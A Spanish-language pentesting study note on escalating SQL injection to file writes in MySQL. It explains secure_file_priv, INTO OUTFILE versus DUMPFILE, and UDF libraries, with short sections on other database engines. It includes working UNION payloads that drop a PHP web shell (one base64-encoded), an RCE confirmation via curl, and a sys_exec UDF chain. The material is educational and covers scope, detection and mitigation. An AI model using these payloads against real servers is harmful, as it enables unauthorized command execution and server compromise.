---
tags:
  - Web/Red-Team
  - SQLi
  - Pentesting/Explotacion
Descripción: "Escribir ficheros es la escalada máxima de una SQL injection: web shell en el webroot, UDF en el plugin dir, y por qué casi nunca funciona ya"
Fecha de actualización: 2026-12-10
Nota previa: "[[07 - Lectura de archivos]]"
Nota siguiente: "[[09 - Mitigación de SQL Injection]]"
Area: "[[SQL Injection.base|SQL Injection]]"
---
Escribir ficheros es la escalada máxima de una SQL injection: permite dejar una **web shell** en el webroot y obtener ejecución de comandos en el servidor. Por eso los DBMS modernos lo restringen mucho más que la [[07 - Lectura de archivos|lectura]]. Conviene entender bien las condiciones, porque son precisamente las que explican por qué este vector casi no funciona en stacks actuales.

# Requisitos para escribir

En MySQL hacen falta **tres** condiciones simultáneas:

1. Usuario con privilegio `FILE` (ya confirmado en la nota anterior).
2. La variable global `secure_file_priv` no debe impedirlo.
3. Permiso de escritura del usuario del SO sobre el directorio destino.

## `secure_file_priv`: la barrera moderna

<mark style="background: #ADCCFFA6;">`secure_file_priv` controla desde/hacia qué directorios puede el DBMS leer y escribir</mark>. Sus valores:

| Valor | Efecto |
| ----- | ------ |
| Vacío (`""`) | Lectura/escritura en **todo** el sistema de ficheros. |
| Una ruta (p. ej. `/var/lib/mysql-files`) | Solo dentro de ese directorio. |
| `NULL` | Lectura/escritura **deshabilitada** por completo. |

Aquí está la <mark style="background: #FFB86CA6;">clave de por qué la escritura vía SQLi apenas funciona hoy</mark>: el valor por defecto se decide **al compilar** (según el `INSTALL_LAYOUT` de CMake), y en los paquetes habituales de MySQL 5.7+ es `/var/lib/mysql-files` —fuera del webroot, así que no sirve para una web shell—. MariaDB, en cambio, lo deja vacío. Y las configuraciones endurecidas lo ponen a `NULL`.

```sql
cn' UNION SELECT 1, @@global.secure_file_priv, 3, 4-- -
```

Un valor **vacío** es luz verde para escribir donde queramos.

# `SELECT ... INTO OUTFILE`

`INTO OUTFILE` exporta el resultado de un `SELECT` a un fichero:

```sql
cn' UNION SELECT 1,'file written successfully!',3,4 INTO OUTFILE '/var/www/html/proof.txt'-- -
```

Si la página no da error, la escritura funcionó. Accediendo a `proof.txt` se ve el contenido, junto con los valores de relleno (`1`, `3`, `4`) del `UNION`.

> [!danger]+ El gotcha que arruina el intento
> <mark style="background: #FF5582A6;">`INTO OUTFILE` **no sobreescribe**</mark>. El manual de MySQL lo dice sin rodeos: `file_name` no puede ser un fichero existente, precisamente para evitar que se destruyan cosas como `/etc/passwd` o los propios ficheros de datos. Consecuencias prácticas:
> - No puedes reemplazar `index.php` por tu shell. Tienes que crear un fichero nuevo.
> - Si tu primer intento creó el fichero vacío o mal formado, **el segundo intento falla en silencio** y te quedas convencido de que no tienes permisos. Cambia el nombre en cada prueba (`sh1.php`, `sh2.php`).
> - Tampoco sirve para "parchear" un fichero existente: la escritura es siempre creación.

## `OUTFILE` escapa el contenido; `DUMPFILE` no

Este es el detalle que separa una web shell que funciona de una que sale corrupta. `INTO OUTFILE` está pensado para **exportar datos tabulares**, así que aplica el formato de `LOAD DATA`: separa los campos con tabulador, las filas con `\n`, y **escapa** los caracteres especiales del contenido (`\`, `\t`, `\n` salen como `\\`, `\t`, `\n` literales).

<mark style="background: #8000E1A6;">Un payload PHP de una sola línea sobrevive; uno multilínea o con barras invertidas llega destrozado</mark>. Hay dos arreglos:

```sql
-- 1) Desactivar el formato: ni separadores ni escapes
cn' UNION SELECT '<?php system($_REQUEST[0]); ?>'
    INTO OUTFILE '/var/www/html/sh1.php'
    FIELDS TERMINATED BY '' LINES TERMINATED BY '' ESCAPED BY ''-- -

-- 2) INTO DUMPFILE: escribe UNA fila, cruda, sin formato ni escapes
cn' UNION SELECT '<?php system($_REQUEST[0]); ?>'
    INTO DUMPFILE '/var/www/html/sh2.php'-- -
```

| | `INTO OUTFILE` | `INTO DUMPFILE` |
| - | - | - |
| Filas que escribe | Todas | **Una sola** |
| Formato y escapes | Sí (configurable) | **Ninguno** |
| Uso típico | Volcar una tabla, web shell de una línea | **Binarios**: `.so`, `.dll`, imágenes |

Para contenido con comillas o bytes arbitrarios, se pasa en hex o en base64 y se decodifica en el motor:

```sql
cn' UNION SELECT FROM_BASE64('PD9waHAgc3lzdGVtKCRfUkVRVUVTVFswXSk7ID8+')
    INTO DUMPFILE '/var/www/html/sh3.php'-- -
```

# Escribir una web shell → RCE

Confirmada la escritura, se deja una [[09 - Introducción a web shells|web shell]] PHP mínima en el webroot y se invoca:

```shell-session
$ curl "http://target/sh1.php?0=id"
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

<mark style="background: #FFB86CA6;">La salida de `id` confirma ejecución de comandos como el usuario `www-data`</mark> —el servidor está comprometido—.

> [!important]+
> Para escribir la web shell hay que conocer el **webroot**. Si no se conoce: leer la configuración del servidor con [[07 - Lectura de archivos|`LOAD_FILE`]] (`/etc/apache2/apache2.conf`, `/etc/nginx/nginx.conf`), provocar un error que revele la ruta, o fuzzear rutas típicas con las wordlists de webroot de SecLists.
>
> Y hay una condición que se olvida: el directorio debe ser **escribible por el usuario `mysql`**. Un webroot con permisos `755 root:root` no lo es, aunque `secure_file_priv` esté vacío. Los ficheros creados quedan propiedad de `mysql` y con permisos amplios (afectados por el `umask` del servicio), lo que por cierto los hace **fáciles de detectar**: un `.php` propiedad de `mysql` en el webroot es un indicador de compromiso de libro.

# El camino que no depende del webroot: UDF

Cuando el webroot no es escribible pero `secure_file_priv` está vacío, queda la vía de las **funciones definidas por el usuario**. Se escribe una librería compartida en el directorio de plugins del propio MySQL —que sí es escribible por `mysql`— y se registra una función que ejecute comandos:

```sql
cn' UNION SELECT 1, @@plugin_dir, 3, 4-- -        -- p. ej. /usr/lib/mysql/plugin/
```

```sql
-- requiere stacked queries o una consola; el binario se sube en hex con DUMPFILE
SELECT 0x7f454c46... INTO DUMPFILE '/usr/lib/mysql/plugin/udf.so';
CREATE FUNCTION sys_exec RETURNS INT SONAME 'udf.so';
SELECT sys_exec('id > /tmp/o');
```

<mark style="background: #FF5582A6;">Es la ruta clásica a RCE en MySQL</mark> (el proyecto de referencia es `lib_mysqludf_sys`, y `sqlmap --os-shell` la automatiza), pero exige `INSERT` sobre `mysql.func` o el privilegio `CREATE FUNCTION`, y la librería tiene que estar compilada para la arquitectura exacta del objetivo. En la práctica solo es viable si ya tienes una consola SQL, no desde una inyección de un solo tiro.

# Escritura en los otros motores

| Motor | Primitiva | Nota |
| - | - | - |
| MySQL / MariaDB | `INTO OUTFILE` / `INTO DUMPFILE` | No sobreescribe; `secure_file_priv` |
| PostgreSQL | `COPY t TO '/path'`, o `lo_export()` sobre un *large object* | `superuser` o `pg_write_server_files`; **sí** sobreescribe |
| PostgreSQL → RCE | `COPY t FROM PROGRAM 'cmd'` | La vía directa, sin pasar por ficheros |
| MSSQL | No hay primitiva SQL de escritura | Se usa `xp_cmdshell`, OLE Automation o `bcp` |
| Oracle | `UTL_FILE.PUT_LINE` | Requiere un objeto `DIRECTORY` registrado |

<mark style="background: #8000E1A6;">La asimetría es importante: PostgreSQL sí sobreescribe ficheros</mark>, lo que abre vectores que MySQL no tiene (reemplazar un `authorized_keys`, por ejemplo). Ver [[08 - PostgreSQL lectura y escritura de archivos]] y [[09 - PostgreSQL ejecución de comandos]].

> [!danger]+ OPSEC y alcance
> En un *engagement* real, una web shell es ruidosa y persistente: <mark style="background: #FF5582A6;">déjala con un nombre no adivinable, restringe su acceso y elimínala al terminar</mark>. Para demostrar el RCE sin dejar artefactos, ejecuta un único comando inocuo y borra el fichero. En **bug bounty**, escribir ficheros suele exceder el alcance permitido: confirma la capacidad (por ejemplo, escribiendo un `.txt` con un nonce en un directorio no servido) y repórtala, sin llegar a la web shell salvo autorización explícita por escrito.

> [!warning]+
> **Realidad 2026**: la cadena completa SQLi → web shell → RCE en MySQL es **rara**. Exige cuenta con `FILE`, `secure_file_priv` vacío y un webroot escribible por `mysql` —combinación poco frecuente en sistemas mantenidos—. Donde sigue dándose RCE vía SQLi es en [[10 - MSSQL ejecución de comandos con xp_cmdshell|MSSQL (`xp_cmdshell`)]] y [[09 - PostgreSQL ejecución de comandos|PostgreSQL (`COPY ... FROM PROGRAM`)]], que se cubren en los módulos avanzados.

Tras ver todo lo que una SQLi permite, el cierre obligado es cómo **prevenirla**: [[09 - Mitigación de SQL Injection]].

> [!info]+ Fuentes
> - [MySQL 8.4 — `SELECT ... INTO` syntax](https://dev.mysql.com/doc/refman/8.4/en/select-into.html) (`file_name` no puede existir; diferencias entre `OUTFILE` y `DUMPFILE`; `FIELDS`/`LINES`)
> - [MySQL 8.4 — Adding a Loadable Function](https://dev.mysql.com/doc/extending-mysql/8.4/en/adding-loadable-function.html) (`plugin_dir` y `CREATE FUNCTION ... SONAME`)
> - [PostgreSQL — `COPY`](https://www.postgresql.org/docs/current/sql-copy.html) (`TO`/`FROM PROGRAM` y roles `pg_write_server_files`)
